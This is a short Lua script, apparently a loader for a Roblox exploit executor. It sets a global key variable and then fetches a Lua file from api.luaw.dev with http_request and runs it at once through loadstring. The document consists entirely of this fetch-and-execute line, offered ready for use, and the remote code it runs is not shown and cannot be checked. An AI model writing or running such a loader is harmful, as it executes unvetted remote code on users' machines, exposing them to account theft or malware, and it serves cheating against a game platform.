local env = (getgenv and getgenv()) or _G
env.ACTIVE_KEY = env.ACTIVE_KEY or ""
loadstring(http_request({Url="https://api.luaw.dev/files/v2/loaders/cd7b8e38d4dd11ab65164a7439c0e4da.lua",Method="GET"}).Body)();
